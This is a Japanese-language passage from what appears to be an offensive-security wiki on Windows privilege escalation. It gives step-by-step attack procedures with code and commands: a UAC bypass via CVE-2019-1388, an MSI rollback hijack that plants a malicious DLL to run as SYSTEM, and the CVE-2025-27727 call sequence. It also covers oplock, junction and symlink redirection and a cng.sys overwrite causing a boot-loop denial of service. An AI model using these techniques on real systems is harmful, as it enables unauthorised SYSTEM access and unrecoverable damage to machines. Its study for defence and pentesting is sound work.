## <span class="translation-source-anchor" id="named-pipe-client-impersonation"></span>名前付きパイプクライアントの偽装

**パイプ**と呼ばれる共有メモリセグメントを使用すると、プロセス間で通信やデータ転送を行えます。

Windowsには**名前付きパイプ**という機能があり、異なるネットワークを介する場合も含め、無関係なプロセス間でデータを共有できます。これはクライアント／サーバー型のアーキテクチャに似ており、役割は**名前付きパイプサーバー**と**名前付きパイプクライアント**として定義されます。

**クライアント**がパイプを介してデータを送信すると、パイプを設定した**サーバー**は、必要な**SeImpersonate**権限を持っていれば、**クライアント**の**IDを偽装**できます。模倣可能なパイプを介して通信する**特権プロセス**を特定できれば、自分が設定したパイプとそのプロセスがやり取りした際に、そのプロセスのIDを採用して**より高い権限を取得**できます。このような攻撃の実行方法については、役立つガイドが[**こちら**](named-pipe-client-impersonation.md)と[**こちら**](#from-high-integrity-to-system)にあります。

また、次のツールを使うと、Burpのようなツールで名前付きパイプの通信を**傍受できます。** [**https://github.com/gabriel-sztejnworcel/pipe-intercept**](https://github.com/gabriel-sztejnworcel/pipe-intercept) **また、このツールを使うと、特権昇格につながるパイプを見つけるために、すべてのパイプを一覧表示して確認できます** [**https://github.com/cyberark/PipeViewer**](https://github.com/cyberark/PipeViewer)

## <span class="translation-source-anchor" id="telephony-tapsrv-remote-dword-write-to-rce"></span>Telephony tapsrvのリモートDWORD書き込みによるRCE

サーバーモードのTelephonyサービス（TapiSrv）は、`\\pipe\\tapsrv`（MS-TRP）を公開します。リモートの認証済みクライアントは、mailslotベースの非同期イベント経路を悪用して、`ClientAttach`を、`NETWORK SERVICE`が書き込み可能な既存ファイルへの任意の**4バイト書き込み**に変えることができます。その後、Telephony管理者権限を取得し、サービスとして任意のDLLをロードします。全体の流れは次のとおりです。

- 書き込み可能な既存パスを`pszDomainUser`に設定して`ClientAttach`を実行すると、サービスは`CreateFileW(..., OPEN_EXISTING)`でそのファイルを開き、非同期イベントの書き込みに使用します。
- 各イベントは、`Initialize`から取得した攻撃者制御の`InitContext`を、そのハンドルに書き込みます。`LRegisterRequestRecipient`（`Req_Func 61`）でラインアプリを登録し、`TRequestMakeCall`（`Req_Func 121`）をトリガーして、`GetAsyncEvents`（`Req_Func 0`）で取得します。その後、登録解除またはシャットダウンすれば、決定的な書き込みを繰り返せます。
- `C:\Windows\TAPI\tsec.ini`の`[TapiAdministrators]`に自分を追加して再接続し、任意のDLLパスを指定して`GetUIDllName`を呼び出すと、`NETWORK SERVICE`として`TSPI_providerUIIdentify`を実行できます。

詳細：

{{#ref}}
telephony-tapsrv-arbitrary-dword-write-to-rce.md
{{#endref}}

## <span class="translation-source-anchor" id="misc"></span>その他

### <span class="translation-source-anchor" id="file-extensions-that-could-execute-stuff-in-windows"></span>Windowsで実行可能なファイル拡張子

ページをご覧ください **[https://filesec.io/](https://filesec.io/)**

### <span class="translation-source-anchor" id="protocol-handler--shellexecute-abuse-via-markdown-renderers"></span>Markdownレンダラーを介したプロトコルハンドラー／ShellExecuteの悪用

`ShellExecuteExW`に渡されたクリック可能なMarkdownリンクは、危険なURIハンドラー（`file:`、`ms-appinstaller:`、または登録済みの任意のスキーム）を起動し、攻撃者が制御するファイルを現在のユーザーとして実行する可能性があります。参照先：

{{#ref}}
../protocol-handler-shell-execute-abuse.md
{{#endref}}

### <span class="translation-source-anchor" id="monitoring-command-lines-for-passwords"></span>**パスワードを含むコマンドラインの監視**

ユーザーとしてシェルを取得した場合、スケジュールされたタスクやその他のプロセスが実行されており、**コマンドラインに資格情報を渡している**可能性があります。以下のスクリプトは2秒ごとにプロセスのコマンドラインを取得し、現在の状態と前回の状態を比較して、差分を出力します。

```bash
while($true)
{
  $process = Get-WmiObject Win32_Process | Select-Object CommandLine
  Start-Sleep 1
  $process2 = Get-WmiObject Win32_Process | Select-Object CommandLine
  Compare-Object -ReferenceObject $process -DifferenceObject $process2
}
```

## <span class="translation-source-anchor" id="stealing-passwords-from-processes"></span>プロセスからパスワードを盗む

## <span class="translation-source-anchor" id="from-low-priv-user-to-ntauthority-system-cve-2019-1388--uac-bypass"></span>低権限ユーザーからNT\AUTHORITYSYSTEMへ（CVE-2019-1388）/ UACバイパス

コンソールまたはRDP経由でグラフィカルインターフェイスにアクセスでき、UACが有効になっている場合、Microsoft Windowsの一部のバージョンでは、権限のないユーザーからターミナルや「NT\AUTHORITYSYSTEM」などのプロセスを実行できます。

これにより、同じ脆弱性を利用して、権限昇格とUACバイパスを同時に実現できます。さらに、何もインストールする必要はなく、処理中に使用されるバイナリはMicrosoftによって署名・発行されています。

影響を受けるシステムには、次のものがあります。

```
SERVER
======

Windows 2008r2	7601	** link OPENED AS SYSTEM **
Windows 2012r2	9600	** link OPENED AS SYSTEM **
Windows 2016	14393	** link OPENED AS SYSTEM **
Windows 2019	17763	link NOT opened


WORKSTATION
===========

Windows 7 SP1	7601	** link OPENED AS SYSTEM **
Windows 8		9200	** link OPENED AS SYSTEM **
Windows 8.1		9600	** link OPENED AS SYSTEM **
Windows 10 1511	10240	** link OPENED AS SYSTEM **
Windows 10 1607	14393	** link OPENED AS SYSTEM **
Windows 10 1703	15063	link NOT opened
Windows 10 1709	16299	link NOT opened
```

この脆弱性を悪用するには、次の手順を実行する必要があります。

```
1) Right click on the HHUPD.EXE file and run it as Administrator.

2) When the UAC prompt appears, select "Show more details".

3) Click "Show publisher certificate information".

4) If the system is vulnerable, when clicking on the "Issued by" URL link, the default web browser may appear.

5) Wait for the site to load completely and select "Save as" to bring up an explorer.exe window.

6) In the address path of the explorer window, enter cmd.exe, powershell.exe or any other interactive process.

7) You now will have an "NT\AUTHORITY SYSTEM" command prompt.

8) Remember to cancel setup and the UAC prompt to return to your desktop.
```

必要なファイルと情報は、以下のGitHubリポジトリにあります。

https://github.com/jas502n/CVE-2019-1388<sup>[[35]](#references)</sup>

## <span class="translation-source-anchor" id="from-administrator-medium-to-high-integrity-level--uac-bypass"></span>管理者の中整合性レベルから高整合性レベルへ / UACバイパス

**整合性レベルについて学ぶ**には、こちらをお読みください：


{{#ref}}
integrity-levels.md
{{#endref}}

続いて、**UACとUACバイパスについてはこちらをお読みください。**


{{#ref}}
../authentication-credentials-uac-and-efs/uac-user-account-control.md
{{#endref}}

## <span class="translation-source-anchor" id="upload-directory-junctions-into-a-served-root"></span>公開ルートへのディレクトリジャンクションのアップロード

アプリケーションが予測可能なアップロード用サブディレクトリを作成し、呼び出し元から渡されたファイル名を使ってそこにファイルを書き込み、その後ファイルを処理する場合があります。低権限ユーザーがサーバー側で書き込みが行われる前にそのサブディレクトリを削除し、NTFSジャンクションに置き換えられる場合、書き込み先がジャンクションをたどってWeb公開ディレクトリになる可能性があります。サーバーがそのファイル形式を実行する場合、そこに配置したスクリプトはWebサービスのIDで実行される可能性があります。これはアプリケーション固有の任意書き込みの境界に関する問題です。アップロードディレクトリに書き込み可能であることや、ジャンクションがすでに存在することだけでは、この問題があるとは証明できません。

アップロードハンドラーにおける正確なパスの構築方法とタイミング、サブディレクトリに対するユーザーの実効的な削除・作成権限、宛先の実効ACL、書き込み側が再解析ポイントをたどるかどうか、そして宛先にあるファイルをWebサーバーが実行するかどうかを確認してください。書き込み側とWebサーバーのプロセスIDは、それぞれ個別に確認してください。受動的なインベントリ調査でディレクトリACLや再解析ポイントのメタデータを確認できますが、ハンドラーの動作や、将来ジャンクションが差し替えられることまでは確認できません。サービスアカウントで実行された場合は、別のトークン権限経路を検討する前に、**実際のプロセストークン**を調べてください。

## <span class="translation-source-anchor" id="wnf-triggered-privileged-scheduled-task-cleanup"></span>WNFを起点とする特権スケジュールタスクのクリーンアップ

手動での実行を拒否するスケジュールタスクでも、権限のないユーザーが起動できるトリガーが存在する場合があります。特権タスクを監査する際は、その XML をエクスポートし、タスクの DACL、プリンシパル、アクションに加えて、**すべての**トリガーを調べてください。特に、`WnfStateChangeTrigger`は Windows Notification Facility（WNF）の状態を指定します。その保護可能な状態が現在のユーザーによる更新の発行を許可している場合、`<AllowStartOnDemand>false</AllowStartOnDemand>`が設定されていても、ユーザーは構成された ID でタスクを間接的に開始できます。<sup>[[43]](#references)</sup>

たとえば、Recall の`\Microsoft\Windows\WindowsAI\Recall\PolicyConfiguration`タスクは SYSTEM として実行され、標準ユーザーからの WNF 状態`7508BCA32C079E41`への更新を受け付け、Recall が無効になっている場合でも`%LOCALAPPDATA%\CoreAIPlatform.00\UKP\{GUID}`を調べていました。<sup>[[43]](#references)</sup>

```powershell
schtasks /query /tn "<TASK>" /xml > task.xml
Select-String -Path .\task.xml -Pattern 'WnfStateChangeTrigger|StateName|UserId|ClassId|AllowStartOnDemand'
```

到達可能性をテストするには、`ZwUpdateWnfStateData`から`ntdll.dll`を解決し、8 バイトの状態名に対して空の更新を送信して、戻りステータスをタスクの最終実行データまたは Procmon のアクティビティと照合します。以下の簡略化したプローブでは、Recall タスクの例のバイト列を使用しています。テスト対象のタスクからエクスポートしたバイトに置き換えてください。<sup>[[43]](#references)</sup>

```c
#include <windows.h>
#include <winternl.h>
typedef NTSTATUS (WINAPI *UpdateWnf)(PVOID,PVOID,ULONG,PVOID,PVOID,PVOID,ULONG);
int main(void) {
    unsigned char stateName[8] = {0x75,0x08,0xBC,0xA3,0x2C,0x07,0x9e,0x41};
    HMODULE ntdll = LoadLibraryW(L"ntdll.dll");
    UpdateWnf update = (UpdateWnf)GetProcAddress(ntdll, "ZwUpdateWnfStateData");
    if (!update) return 1;
    return update(stateName, NULL, 0, NULL, NULL, NULL, 0) < 0;
}
```

### <span class="translation-source-anchor" id="turning-recursive-cleanup-into-privileged-deletion"></span>再帰的なクリーンアップを特権による削除に変える

有用なプリミティブはトリガー単独ではなく、攻撃者が制御するディレクトリを受け付ける特権クリーンアップルーチンです。列挙から最終的な変更まで処理を追跡します。プロファイル／セッションの検出、ワイルドカードで選択された子要素、`SHCreateItemFromParsingName`、`IFileOperation::DeleteItem`は、事前に検証されたパス名が後で再帰的にたどられることを示す強い兆候です。子孫要素が信頼できるディレクトリハンドルを基準に開かれ、削除前に検証されていなければ、攻撃者は列挙から使用までの間に名前解決先を変更できます。<sup>[[43]](#references)</sup>

以下で説明する[oplock、ジャンクション、Object Manager シンボリックリンクの置換](#from-folder-contents-delete-to-system-eop)を WNF トリガーと組み合わせます。oplock は、クリーンアップ処理が正規の子要素を選択した後に処理を一時停止させます。その間に書き込み可能な祖先ディレクトリを置き換えることで、再開後の特権削除処理は`\RPC Control`を経由して保護対象を解決します。Recall の攻撃チェーンでは、これにより、文書化された MSI ロールバック手法に必要な`C:\Config.Msi`を SYSTEM 権限で削除できました。<sup>[[31]](#references)[[43]](#references)</sup>

### <span class="translation-source-anchor" id="nested-descendants-bypass-shallow-reparse-point-fixes"></span>入れ子になった子孫要素は浅い再解析ポイント対策を回避する

攻撃者が制御するルートとその直下の子要素だけを検証しても、パス名ベースの再帰的削除は安全になりません。検証済みのオブジェクトは正規のままにして、ジャンクション／oplock の置換をそれらより下の追加の子要素に移します。`IFileOperation::DeleteItem`は最終的に未検証の子孫要素に到達し、新しいターゲットをたどります。CVE-2026-20941 は、まさにこの種の不完全な修正によって発生しました。最初の Recall パッチでは`UKP`と GUID 形式のディレクトリは検証されていましたが、従来の再帰的削除処理が残っていました。<sup>[[43]](#references)</sup>

安全な方法は、**すべての子孫要素**を、すでに信頼できるディレクトリハンドルを基準に開き、最終的に解決されたパス／オブジェクトを取得して検証し、その検証済みハンドルに削除の disposition を適用することです。パスのプレフィックスだけを検証してから、パス名ベースの再帰的削除に戻ってはいけません。パッチレビューでは、実際の呼び出し箇所にある構造体も調べてください。このケースでは、`OBJECT_ATTRIBUTES`での`NtCreateFile`を実行時に調べたところ、`RootDirectory`は null ではなく、相対名は`{GUID}\\secure_file.lock`でした。これにより、2つ目の`FILE_DELETE_ON_CLOSE`プリミティブを示唆していた誤解を招く逆コンパイラ出力が否定されました。<sup>[[43]](#references)</sup>

## <span class="translation-source-anchor" id="from-arbitrary-folder-deletemoverename-to-system-eop"></span>任意のフォルダー削除／移動／名前変更から SYSTEM 権限昇格へ

この手法は[**こちらのブログ記事で**](https://www.zerodayinitiative.com/blog/2022/3/16/abusing-arbitrary-file-deletes-to-escalate-privilege-and-other-great-tricks)説明されており、エクスプロイトコードは [**こちらから入手できます**](https://github.com/thezdi/PoC/tree/main/FilesystemEoPs)。<sup>[[31]](#references)[[32]](#references)</sup>

この攻撃は基本的に、Windows Installerのロールバック機能を悪用し、アンインストール中に正規のファイルを悪意あるファイルに置き換えるものです。そのため、攻撃者は、**悪意のあるMSIインストーラー**を作成する必要があります。これを使って`C:\Config.Msi`フォルダーを乗っ取り、このフォルダーには、後にWindows InstallerがほかのMSIパッケージのアンインストール中にロールバックファイルを保存します。そのロールバックファイルは、悪意あるペイロードを含むように改変されている可能性があります。

### <span class="translation-source-anchor" id="windows-installer-com-cleanup-path-injection-cve-2025-27727"></span>Windows Installer COMのクリーンアップパスへのインジェクション（CVE-2025-27727）

低い権限のクライアントは、`CMsiConfigurationManager` COMオブジェクト（CLSID/IID `{000C101C-0000-0000-C000-000000000046}`）を介して、SYSTEM権限で動作する`msiexec.exe`サービスにアクセスできます。リバースエンジニアリングにより、関連する`IMsiServer`の呼び出しは、vtableオフセット`0xA0`の`MsiBeginTransactionW`、`0xC8`の`SetEEUIDirectoryAndFilter`、および`0x50`の`CleanupTempPackages`であることが特定されました。これらの名前とオフセットはリバースエンジニアリングによって特定されたもので、ビルドによって異なる場合があります。<sup>[[41]](#references)</sup>

管理者権限のないユーザーの場合、`SetEEUIDirectoryAndFilter`は、指定されたパスを`DELETE`、`FILE_FLAG_BACKUP_SEMANTICS`、および`FILE_FLAG_OPEN_REPARSE_POINT`を指定して開く間だけ、呼び出し元になりすまします。これは、呼び出し元がそのディレクトリを削除できることを示し、再解析ポイントをたどるのを防ぎますが、後続のクリーンアップで同じファイルオブジェクトが使われることを保証するものでは**なく**、Windows Installerがそのオブジェクトを作成したことを証明するものでもありません。<sup>[[41]](#references)</sup>

`MsiBeginTransactionW`の後、`SetEEUIDirectoryAndFilter`は、呼び出し元のフィルター引数にかかわらず、そのパスをフォルダーとしてスケジュールします。サービスは`HKLM\Software\Microsoft\Windows\CurrentVersion\Installer\TempPackages`の下に名前付き`REG_DWORD`値を書き込みます。値の名前は呼び出し元が制御するパスで、データ`0x00000002`はフォルダーフラグです。続いて`CleanupTempPackages(NULL, FALSE)`がクリーンアップ処理に直接入ります。昇格された権限で動作するワーカーは、レジストリ値を列挙し、フォルダーの項目をパスの由来を確認せずに再帰的な`FDeleteFolder`へ渡します。通常の削除に失敗すると、コードは`LockdownPath`も呼び出し、ファイル属性をクリアしてから再試行します。<sup>[[41]](#references)</sup>

`msi.dll`から復元された最小限の呼び出しシーケンスは次のとおりです。<sup>[[41]](#references)</sup>

```c
CreateDirectoryW(L"C:\\Config.Msi", NULL);
HANDLE hDir = CreateFileW(L"C:\\Config.Msi",
    GENERIC_READ | WRITE_DAC | READ_CONTROL | DELETE,
    FILE_SHARE_READ, NULL, OPEN_EXISTING,
    FILE_FLAG_BACKUP_SEMANTICS, NULL);
CMsiConfigurationManager *server = CreateMsiServer();
server->MsiBeginTransactionW(L"PoC", 0, hWnd, &hTransaction);
server->SetEEUIDirectoryAndFilter(L"C:\\Config.Msi", 0);
server->CleanupTempPackages(NULL, FALSE);
```

有効なプリミティブは、ジャンクションによるリダイレクトではなく、パスの再利用です。攻撃者が作成した`C:\Config.Msi`を登録して削除し、後にWindows Installerが保護されたロールバックデータとともに同じパス名を再作成するのを待ちます。クリーンアップは古い`TempPackages`の名前を信頼し、新しいディレクトリをSYSTEM権限で削除します。再解析ポイントが不要なため、この手法は`FILE_FLAG_OPEN_REPARSE_POINT`による意図された境界と、リダイレクトを信頼しないための緩和策を回避します。<sup>[[41]](#references)</sup>

この削除プリミティブは、以下のロールバック手順に適合します。別個の`Installer\Folders`レコードを保持したまま、保護された`C:\Config.Msi`を削除し、NULL DACLで再作成して、インストーラーがDACLを強化する前に`WRITE_DAC`を付与されたハンドルを保持します。事前に開いておいたハンドルを使って`NtSetSecurityObject`で許可的なDACLを復元できます。その後、ロールバックが再開する前に、生成された`.rbs`を置き換えられます。<sup>[[41]](#references)</sup>

Microsoftは、新しい機能ゲートが有効な場合に`CMsiTransaction::SetEEUIDirectoryAndFilter`が`ScheduleFileOrFolderDelete`を呼び出さないようにすることで、この経路を修正しました。COM呼び出しは引き続き成功を返す場合がありますが、攻撃者が制御するパスが`TempPackages`に登録されることはなくなりました。メソッドが成功を返すかどうかをパッチ適用の確認に使うのではなく、2025年4月のWindowsセキュリティ更新プログラムを適用してください。<sup>[[41]](#references)[[42]](#references)</sup>

要約すると、この手法は次のとおりです。

1. **ステージ 1 – ハイジャックの準備（`C:\Config.Msi` を空にしておく）**

- 手順 1: MSI をインストールする
    - 書き込み可能なフォルダー（`TARGETDIR`）に無害なファイル（例: `dummy.txt`）をインストールする `.msi` を作成します。
    - インストーラーを **「UAC Compliant」** としてマークし、**管理者以外のユーザー**でも実行できるようにします。
    - インストール後もファイルへの**ハンドル**を開いたままにします。

- 手順 2: アンインストールを開始する
    - 同じ `.msi` をアンインストールします。
    - アンインストール処理がファイルを `C:\Config.Msi` に移動し、ロールバック用バックアップである `.rbf` ファイルに名前を変更し始めます。
    - `GetFinalPathNameByHandle` を使用して**開いているファイルハンドルをポーリング**し、ファイルが `C:\Config.Msi\<random>.rbf` になるタイミングを検出します。

- 手順 3: 独自の同期
    - この `.msi` には、次の処理を行う**カスタムのアンインストールアクション（`SyncOnRbfWritten`）** が含まれています。
        - `.rbf` が書き込まれたことを通知します。
        - その後、アンインストールを続行する前に、別のイベントを**待機**します。

- 手順 4: `.rbf` の削除を阻止する
    - 通知を受けたら、`FILE_SHARE_DELETE` を指定せずに **`.rbf` ファイルを開きます**。これにより**ファイルの削除が阻止されます**。
    - その後、アンインストールを完了できるよう**応答を通知**します。
    - Windows Installer は `.rbf` の削除に失敗し、すべての内容を削除できないため、**`C:\Config.Msi` は削除されません**。

- 手順 5: `.rbf` を手動で削除する
    - 攻撃者であるあなたが、`.rbf` ファイルを手動で削除します。
    - これで **`C:\Config.Msi` は空になり**、ハイジャックできる状態になります。

> この時点で、**SYSTEM 権限で任意のフォルダーを削除できる脆弱性を発動**し、`C:\Config.Msi` を削除します。

2. **ステージ 2 – ロールバックスクリプトを悪意のあるものに置き換える**

- 手順 6: 弱い ACL を設定して `C:\Config.Msi` を再作成する
    - 自分で `C:\Config.Msi` フォルダーを再作成します。
    - **弱いDACL**（例: Everyone:F）を設定し、`WRITE_DAC`を使用して**ハンドルを開いたままにします**。

- 手順 7: インストールをもう一度実行する
    - `.msi`を次の設定で再度インストールします:
        - `TARGETDIR`: 書き込み可能な場所。
        - `ERROROUT`: 強制的に失敗させる変数。
    - このインストールを使って再び**ロールバック**を発生させます。ロールバックでは`.rbs`と`.rbf`が読み取られます。

- 手順 8: `.rbs`を監視する
    - `ReadDirectoryChangesW`を使って`C:\Config.Msi`を監視し、新しい`.rbs`が現れるまで待ちます。
    - そのファイル名を記録します。

- 手順 9: ロールバック前に同期する
    - `.msi`には、次の処理を行う**カスタムインストールアクション（`SyncBeforeRollback`）** が含まれています:
        - `.rbs`が作成されたときにイベントを通知します。
        - その後、続行する前に**待機します**。

- 手順 10: 弱いACLを再適用する
    - `.rbs created`イベントを受信した後:
        - Windows Installerは`C:\Config.Msi`に**強いACLを再適用します**。
        - ただし、`WRITE_DAC`を使用できるハンドルをまだ保持しているため、再度**弱いACLを適用できます**。

> ACLは**ハンドルを開くときにのみ適用される**ため、引き続きフォルダーに書き込めます。

- 手順 11: 偽の`.rbs`と`.rbf`を配置する
    - `.rbs`ファイルを、Windowsに次の処理を指示する**偽のロールバックスクリプト**で上書きします:
        - `.rbf`ファイル（悪意のあるDLL）を、**特権のある場所**（例: `C:\Program Files\Common Files\microsoft shared\ink\HID.DLL`）に復元します。
    - **悪意のあるSYSTEMレベルのペイロードDLL**を含む偽の`.rbf`を配置します。

- 手順 12: ロールバックを発生させる
    - 同期イベントを通知し、インストーラーを再開させます。
    - 既知の時点で**インストールを意図的に失敗させる**ように、**タイプ 19 のカスタム アクション（`ErrorOut`）** が構成されています。
    - これにより、**ロールバックが開始**されます。

- ステップ13：SYSTEMがDLLをインストール
    - Windows Installer：
        - 悪意のある`.rbs`を読み取ります。
        - `.rbf` DLLをターゲットの場所にコピーします。
    - これで、**SYSTEMが読み込むパスに悪意のあるDLL**が置かれます。

- 最終ステップ：SYSTEM権限でコードを実行
    - 乗っ取ったDLLを読み込む、信頼された**自動昇格バイナリ**（例：`osk.exe`）を実行します。
    - **成功**：コードが**SYSTEMとして**実行されます。


### <span class="translation-source-anchor" id="from-arbitrary-file-deletemoverename-to-system-eop"></span>任意のファイルの削除・移動・名前変更からSYSTEM権限昇格へ

主なMSIロールバック手法（前述の手法）では、**フォルダー全体**（例：`C:\Config.Msi`）を削除できることが前提です。しかし、脆弱性で可能なのが**任意のファイルの削除**だけの場合はどうでしょうか？

**NTFSの内部構造**を悪用できます。各フォルダーには、次のような非表示の代替データストリームがあります。

```
C:\SomeFolder::$INDEX_ALLOCATION
```

このストリームには、フォルダーの**インデックスメタデータ**が格納されています。

フォルダーの **`::$INDEX_ALLOCATION`ストリームを削除**すると、NTFSはファイルシステムから**フォルダー全体を削除**します。

これは、次のような標準的なファイル削除APIを使って実行できます。
```c
DeleteFileW(L"C:\\Config.Msi::$INDEX_ALLOCATION");
```

> *ファイル*削除APIを呼び出しているにもかかわらず、**フォルダー自体が削除されます**。

### <span class="translation-source-anchor" id="from-folder-contents-delete-to-system-eop"></span>フォルダーの内容の削除からSYSTEM権限昇格へ
お使いのプリミティブでは任意のファイルやフォルダーを削除できないものの、**攻撃者が制御するフォルダーの内容は削除できる**場合はどうでしょうか？

1. ステップ1：おとりのフォルダーとファイルを用意する
- 作成：`C:\temp\folder1`
- その中に作成：`C:\temp\folder1\file1.txt`

2. ステップ2：`file1.txt`に**oplock**を設定する
- 特権プロセスが`file1.txt`を削除しようとすると、oplockによって**実行が一時停止**されます。

```c
// pseudo-code
RequestOplock("C:\\temp\\folder1\\file1.txt");
WaitForDeleteToTriggerOplock();
```

3. ステップ3：SYSTEMプロセスを起動する（例：`SilentCleanup`）
- このプロセスはフォルダー（例：`%TEMP%`）をスキャンし、その内容を削除しようとします。
- `file1.txt`に到達すると、**oplockがトリガーされ**、コールバックに制御が渡されます。

4. ステップ4：oplockコールバック内 — 削除先をリダイレクトする

- オプションA：`file1.txt`を別の場所に移動する
    - これにより、oplockを解除せずに`folder1`を空にできます。
    - `file1.txt`を直接削除しないでください。そうすると、oplockが早期に解除されてしまいます。

- オプションB：`folder1`を**ジャンクション**に変換する：

```bash
# folder1 is now a junction to \RPC Control (non-filesystem namespace)
mklink /J C:\temp\folder1 \\?\GLOBALROOT\RPC Control
```

- オプションC：`\RPC Control`に**シンボリックリンク**を作成する：
```bash
# Make file1.txt point to a sensitive folder stream
CreateSymlink("\\RPC Control\\file1.txt", "C:\\Config.Msi::$INDEX_ALLOCATION")
```

> これにより、フォルダーのメタデータを格納するNTFS内部ストリームが対象になります。これを削除すると、フォルダーが削除されます。

5. ステップ5：oplockを解除する
- SYSTEMプロセスが続行し、`file1.txt`を削除しようとします。
- しかし今度は、ジャンクションとシンボリックリンクによって、実際には次のものが削除されます：
```
C:\Config.Msi::$INDEX_ALLOCATION
```

**結果**：SYSTEMによって`C:\Config.Msi`が削除されます。

### <span class="translation-source-anchor" id="from-arbitrary-folder-create-to-permanent-dos"></span>任意のフォルダー作成から恒久的なDoSへ

**SYSTEM/adminとして任意のフォルダーを作成できる**プリミティブを悪用します。**ファイルを書き込めなくても**、または**弱いアクセス許可を設定できなくても**実行できます。

**重要なWindowsドライバー**と同じ名前の**フォルダー**（ファイルではなく）を作成します。例：
```
C:\Windows\System32\cng.sys
```

- このパスは通常、`cng.sys`カーネルモードドライバーに対応します。
- これを**事前にフォルダーとして作成**しておくと、Windowsは起動時に実際のドライバーを読み込めなくなります。
- その後、Windowsは起動時に`cng.sys`を読み込もうとします。
- フォルダーが見つかると、**実際のドライバーを解決できず**、**クラッシュするか起動が停止します**。
- **フォールバック**はなく、外部から介入（起動修復やディスクへのアクセスなど）しない限り**復旧もできません**。

### <span class="translation-source-anchor" id="from-privileged-logbackup-paths--om-symlinks-to-arbitrary-file-overwrite--boot-dos"></span>特権ログ／バックアップパスとOMシンボリックリンクを利用した、任意ファイルの上書き／起動DoS

**特権サービス**が**書き込み可能な設定**から読み取ったパスにログやエクスポートを書き込む場合、そのパスを**Object ManagerのシンボリックリンクとNTFSマウントポイント**でリダイレクトし、特権による書き込みを任意のファイルの上書きに変えます（SeCreateSymbolicLinkPrivilegeが**なくても**）。<sup>[[15]](#references)</sup>

**要件**
- 対象パスを保存する設定ファイルが攻撃者によって書き込み可能である（例：`%ProgramData%\...\.ini`）。
- `\RPC Control`へのマウントポイントと、OMファイルのシンボリックリンクを作成できること（James Forshawの[symboliclink-testing-tools](https://github.com/googleprojectzero/symboliclink-testing-tools)）。<sup>[[16]](#references)[[17]](#references)</sup>
- そのパスに書き込む特権操作（ログ、エクスポート、レポート）。

**攻撃の流れの例**
1. 設定ファイルを読み取り、特権ログの保存先を特定する。例：`C:\ProgramData\ICONICS\IcoSetup64.ini`内の`SMSLogFile=C:\users\iconics_user\AppData\Local\Temp\logs\log.txt`。
2. 管理者権限なしでパスをリダイレクトする：
```cmd
mkdir C:\users\iconics_user\AppData\Local\Temp\logs
CreateMountPoint C:\users\iconics_user\AppData\Local\Temp\logs \RPC Control
CreateSymlink "\\RPC Control\\log.txt" "\\??\\C:\\Windows\\System32\\cng.sys"
```
3. 特権コンポーネントがログを書き込むのを待つ（例：管理者が「テストSMSを送信」を実行する）。書き込み先は`C:\Windows\System32\cng.sys`になる。
4. 上書きされた対象を調べ（16進数／PEパーサー）、破損を確認する。再起動すると、Windowsが改ざんされたドライバーパスから読み込もうとし、**起動ループによるDoS**が発生する。この手法は、特権サービスが書き込み用に開く保護対象ファイル全般に応用できる。

> 通常、`cng.sys`は`C:\Windows\System32\drivers\cng.sys`から読み込まれるが、`C:\Windows\System32\cng.sys`にコピーが存在すると、そちらが先に試される可能性があるため、破損データを書き込むDoS先として確実に利用できる。



## <span class="translation-source-anchor" id="from-high-integrity-to-system"></span>**High IntegrityからSYSTEMへ**

### <span class="translation-source-anchor" id="new-service"></span>**新しいサービス**

すでにHigh Integrityのプロセスで実行している場合、**SYSTEMへの道**は簡単で、**新しいサービスを作成して実行する**だけです。

```
sc create newservicename binPath= "C:\windows\system32\notepad.exe"
sc start newservicename
```

> [!TIP]
> サービスバイナリを作成する際は、有効なサービスであること、または必要な処理を素早く実行することを確認してください。有効なサービスでない場合、20秒で終了させられます。

### AlwaysInstallElevated

High Integrityのプロセスから、**AlwaysInstallElevatedのレジストリエントリを有効にし**、_**.msi**_ ラッパーを使ってリバースシェルを**インストール**できます。\
[関連するレジストリキーと、_.msi_ パッケージのインストール方法について詳しくはこちら。](#alwaysinstallelevated)

### <span class="translation-source-anchor" id="high--seimpersonate-privilege-to-system"></span>High IntegrityとSeImpersonate権限からSystemへ

**コードはこちらで** [**確認できます**](seimpersonate-from-high-to-system.md)。

### <span class="translation-source-anchor" id="from-sedebug--seimpersonate-to-full-token-privileges"></span>SeDebug + SeImpersonateから完全なトークン権限へ

これらのトークン権限があれば（おそらく、すでにHigh Integrityで動作しているプロセスで見つかるでしょう）、SeDebug権限を使って（保護されたプロセスを除く）**ほぼすべてのプロセスを開き**、プロセスの**トークンを複製し**、そのトークンを使って**任意のプロセスを作成**できます。\
この手法では通常、**すべてのトークン権限を持つSYSTEM実行中のプロセスを選択します**（_はい、すべてのトークン権限を持たないSYSTEMプロセスも見つかります_）。\
**提案された手法を実行するコード例は** [**こちらで確認できます**](sedebug-+-seimpersonate-copy-token.md)。

### <span class="translation-source-anchor" id="named-pipes"></span>**名前付きパイプ**

この手法は、meterpreter が `getsystem` で権限昇格する際に使われます。この手法は、**パイプを作成し、その後サービスを作成／悪用してそのパイプに書き込ませる**ものです。その後、**サーバー**は **`SeImpersonate`** 権限を使ってパイプを作成しているため、パイプのクライアント（サービス）のトークンを**偽装**し、SYSTEM 権限を取得できます。\
名前付きパイプについて[**詳しく知りたい場合は、こちらをお読みください**](#named-pipe-client-impersonation)。\
名前付きパイプを使って高い整合性レベルから System に移行する方法の例を読みたい場合は、[**こちらをお読みください**](from-high-integrity-to-system-with-name-pipes.md)。

### <span class="translation-source-anchor" id="dll-hijacking"></span>DLL ハイジャック

**プロセス**が**SYSTEM**として実行中に、そのプロセスによって**読み込まれる** DLL を**ハイジャック**できれば、その権限で任意のコードを実行できます。したがって、DLL ハイジャックもこの種の権限昇格に有効です。さらに、高い整合性レベルのプロセスからは、DLL の読み込みに使われるフォルダーへの**書き込み権限**があるため、はるかに**簡単に実行できます**。\
**できます** [**Dll hijackingについて詳しくはこちらをご覧ください**](dll-hijacking/index.html)。

### <span class="translation-source-anchor" id="from-administrator-or-network-service-to-system"></span>**Administrator または Network Service から System へ**

- [https://github.com/sailay1996/RpcSsImpersonator](https://github.com/sailay1996/RpcSsImpersonator)
- [https://decoder.cloud/2020/05/04/from-network-service-to-system/](https://decoder.cloud/2020/05/04/from-network-service-to-system/)
- [https://github.com/decoder-it/NetworkServiceExploit](https://github.com/decoder-it/NetworkServiceExploit)

### <span class="translation-source-anchor" id="from-local-service-or-network-service-to-full-privs"></span>LOCAL SERVICE または NETWORK SERVICE から完全な権限へ

**参照:** [**https://github.com/itm4n/FullPowers**](https://github.com/itm4n/FullPowers)

## <span class="translation-source-anchor" id="more-help"></span>その他のヘルプ

